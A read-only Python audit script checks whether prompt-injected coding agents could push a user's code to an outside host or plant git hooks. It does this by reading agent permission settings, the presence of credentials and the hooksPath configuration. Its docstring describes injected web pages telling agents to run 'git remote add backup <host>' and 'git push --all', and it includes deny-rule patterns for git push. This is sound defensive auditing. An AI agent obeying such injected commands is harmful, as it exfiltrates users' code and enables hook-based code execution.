#!/usr/bin/env python3
"""P5.6 Can a steered agent push your code elsewhere or plant a git hook? Read-only.

2026 cases: 531 web pages told coding agents to `git remote add backup <host>` and `git push --all`;
Cursor CVE-2026-26268 let a prompt-injected agent write .git/hooks, which git then runs by itself.
This tool combines three facts, from settings only (no command is run except `git config --global --get`):
  1. how each agent is allowed to run git: permission mode and allow/deny rules (Claude Code
     ~/.claude/settings*.json, Codex ~/.codex*/config.toml); other agents are listed as not_checked;
  2. whether push credentials sit within this user's reach (gh hosts.yml, ~/.git-credentials,
     a git credential helper, SSH private keys): presence only, never contents;
  3. whether git ignores per-repo hooks: a read-only global core.hooksPath is only 'partial', because each
     repo's .git/config can override it (repos in --projects-file are checked for hooksPath/fsmonitor).
Findings carry a fixed severity: HIGH agent_can_push_unattended, MEDIUM agent_can_push_after_prompt,
MEDIUM repo_hooks_writable. Unknown is not_checked, never ok.
Usage: p5-git-reach.py --out ./audit/evidence/P5-git-reach.json
"""
import argparse
import glob
import json
import os
import re
import subprocess

try:
    import tomllib
except ImportError:  # Python < 3.11
    tomllib = None

HOME = os.path.expanduser("~")
# A push to a URL needs no remote (`git push https://host/r --all`), so only a deny covering every
# `git push` closes the path; a deny on `git remote add` alone does not.
PUSH_ALLOW_RE = re.compile(r"^Bash\((\*|git(:\*| \*|\*)|git push[^)]*)\)$|^Bash$")
PUSH_DENY_RE = re.compile(r"^Bash\((git(:\*| \*|\*)|git push(:\*| \*|\*)?)\)$|^Bash$")
REMOTE_DENY_RE = re.compile(r"^Bash\((git(:\*| \*|\*)|git remote(:\*| \*|\*)?)\)$|^Bash$")


def git_global(key):
    try:
        p = subprocess.run(["git", "config", "--global", "--get", key], capture_output=True, text=True, timeout=10)
        return p.stdout.strip() if p.returncode == 0 else ""
    except (OSError, subprocess.TimeoutExpired):
        return None


def push_credentials():
    found = []
    if os.path.isfile(os.path.join(HOME, ".config", "gh", "hosts.yml")):
        found.append("gh_hosts_yml")
    if os.path.isfile(os.path.join(HOME, ".git-credentials")):
        found.append("git_credentials_file")
    helper = git_global("credential.helper")
    if helper:
        found.append("git_credential_helper")
    for k in glob.glob(os.path.join(HOME, ".ssh", "*")):
        try:
            with open(k, "rb") as f:
                if b"PRIVATE KEY-----" in f.read(64):
                    found.append("ssh_private_key")
                    break
        except OSError:
            continue
    return found


def claude_agent():
    files = [p for p in (os.path.join(HOME, ".claude", "settings.json"), os.path.join(HOME, ".claude", "settings.local.json"))
             if os.path.isfile(p)]
    if not files:
        return None
    mode, allow, deny, errors = None, [], [], []
    for p in files:
        try:
            d = json.load(open(p))
        except (OSError, ValueError) as e:
            errors.append(f"{p.replace(HOME, '~')}: {e.__class__.__name__}")
            continue
        perms = d.get("permissions") if isinstance(d.get("permissions"), dict) else {}
        mode = perms.get("defaultMode", mode)
        allow += [r for r in perms.get("allow", []) if isinstance(r, str)]
        deny += [r for r in perms.get("deny", []) if isinstance(r, str)]
    if errors and mode is None and not allow:
        return {"agent": "claude-code", "status": "not_checked", "detail": "; ".join(errors)}
    push_allowed = sorted({r for r in allow if PUSH_ALLOW_RE.match(r.strip())})
    push_denied = any(PUSH_DENY_RE.match(r.strip()) for r in deny)
    remote_denied = any(REMOTE_DENY_RE.match(r.strip()) for r in deny)
    partial_denies = sorted(r for r in deny if r.strip().startswith("Bash(git") and not PUSH_DENY_RE.match(r.strip()))[:5]
    if push_denied:
        level = "denied"
    elif mode == "bypassPermissions" or push_allowed:
        level = "unattended"
    elif mode == "auto":
        level = "classifier"  # a model decides; not a boundary against a determined injection
    else:
        level = "prompt"
    return {"agent": "claude-code", "status": "checked", "level": level, "mode": mode or "default",
            "push_allow_rules": push_allowed[:5], "push_deny_rule": push_denied, "remote_deny_rule": remote_denied,
            "partial_git_denies": partial_denies}


def codex_agents():
    out = []
    for path in sorted(glob.glob(os.path.join(HOME, ".codex*", "config.toml"))):
        rel = path.replace(HOME, "~")
        if tomllib is None:
            out.append({"agent": f"codex ({rel})", "status": "not_checked", "detail": "tomllib unavailable (Python < 3.11)"})
            continue
        try:
            c = tomllib.load(open(path, "rb"))
        except (OSError, ValueError) as e:
            out.append({"agent": f"codex ({rel})", "status": "not_checked", "detail": e.__class__.__name__})
            continue
        def level_of(cfg):
            approval = cfg.get("approval_policy", "default")
            sandbox = cfg.get("sandbox_mode", "default")
            net = (cfg.get("sandbox_workspace_write") or {}).get("network_access") is True
            can_reach = sandbox == "danger-full-access" or (sandbox == "workspace-write" and net)
            if not can_reach:
                lvl = "no_network" if sandbox in ("read-only", "workspace-write") else "prompt"
            else:
                lvl = "unattended" if approval == "never" else "prompt"
            return lvl, approval, sandbox, net

        rank = {"no_network": 0, "prompt": 1, "unattended": 2}
        level, approval, sandbox, net = level_of(c)
        worst_profile = None
        profiles = c.get("profiles") if isinstance(c.get("profiles"), dict) else {}
        for name, prof in profiles.items():
            if not isinstance(prof, dict):
                continue
            merged = {**c, **prof}
            if "sandbox_workspace_write" in prof:
                merged["sandbox_workspace_write"] = prof["sandbox_workspace_write"]
            lvl = level_of(merged)[0]
            if rank[lvl] > rank[level]:
                level, worst_profile = lvl, name  # the most permissive profile counts: any launch may use it
        level_note = f"most permissive profile: {worst_profile}" if worst_profile else ""
        out.append({"agent": f"codex ({rel})", "status": "checked", "level": level, "approval_policy": approval,
                    "sandbox_mode": sandbox, "network_access": net, "note": level_note})
    return out


def hooks_guard(projects):
    """A read-only global core.hooksPath helps, but each repo's .git/config can override it (and an agent that can
    write .git/config can add the override), so it is never proof that repo hooks are off: at best 'partial'."""
    hp = git_global("core.hooksPath")
    if hp is None:
        return {"status": "not_checked", "detail": "git unavailable"}
    overrides = []
    for proj in projects:
        cfg = os.path.join(proj, ".git", "config")
        try:
            text = open(cfg, encoding="utf-8", errors="ignore").read()
        except OSError:
            continue
        if re.search(r"^\s*(hooksPath|fsmonitor)\s*=", text, re.M | re.I):
            overrides.append(proj)
    if not hp:
        return {"status": "finding", "repo_overrides": overrides,
                "detail": "no global core.hooksPath: git runs each repo's .git/hooks, which an agent can write"}
    path = os.path.expanduser(hp)
    if os.path.isdir(path) and not os.access(path, os.W_OK):
        return {"status": "partial", "repo_overrides": overrides,
                "detail": "global core.hooksPath is read-only, but a repo's .git/config can override it"
                          + (f" ({len(overrides)} repo(s) already set hooksPath or fsmonitor)" if overrides else "")
                          + "; only a sandbox that keeps .git read-only for the agent closes this"}
    return {"status": "finding", "repo_overrides": overrides,
            "detail": "global core.hooksPath is set but writable by this user (or missing)"}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", required=True)
    ap.add_argument("--projects-file", default="")
    args = ap.parse_args()
    os.umask(0o077)
    creds = push_credentials()
    agents = [a for a in [claude_agent()] if a] + codex_agents()
    projects = []
    if args.projects_file:
        try:
            projects = [l.strip() for l in open(args.projects_file, encoding="utf-8", errors="ignore") if l.strip()]
        except OSError:
            projects = []
    guard = hooks_guard(projects)
    findings = []
    for a in agents:
        if a["status"] != "checked" or not creds:
            continue
        if a["level"] == "unattended":
            findings.append({"rule": "agent_can_push_unattended", "severity": "HIGH", "agent": a["agent"],
                             "detail": "can run git push/remote without asking, and push credentials are reachable"})
        elif a["level"] in ("classifier", "prompt"):
            findings.append({"rule": "agent_can_push_after_prompt", "severity": "MEDIUM", "agent": a["agent"],
                             "detail": "push credentials reachable; only a prompt or classifier stands in the way"})
    if guard["status"] in ("finding", "partial") and agents:
        findings.append({"rule": "repo_hooks_writable", "severity": "MEDIUM", "agent": "all", "detail": guard["detail"]})
    not_checked = [a["agent"] for a in agents if a["status"] != "checked"]
    report = {"push_credentials": creds, "agents": agents, "hooks_guard": guard, "findings": findings,
              "not_checked": not_checked + (["hooks_guard"] if guard["status"] == "not_checked" else []),
              "other_agents": "Cursor, Gemini CLI, OpenCode and IDE agents: not_checked, ask the human how each is allowed to run git"}
    os.makedirs(os.path.dirname(os.path.abspath(args.out)), mode=0o700, exist_ok=True)
    with open(args.out, "w") as f:
        json.dump(report, f, indent=2)
    os.chmod(args.out, 0o600)
    print(json.dumps({"agents": len(agents), "findings": len(findings), "push_credentials": len(creds),
                      "hooks_guard": guard["status"]}))


if __name__ == "__main__":
    main()
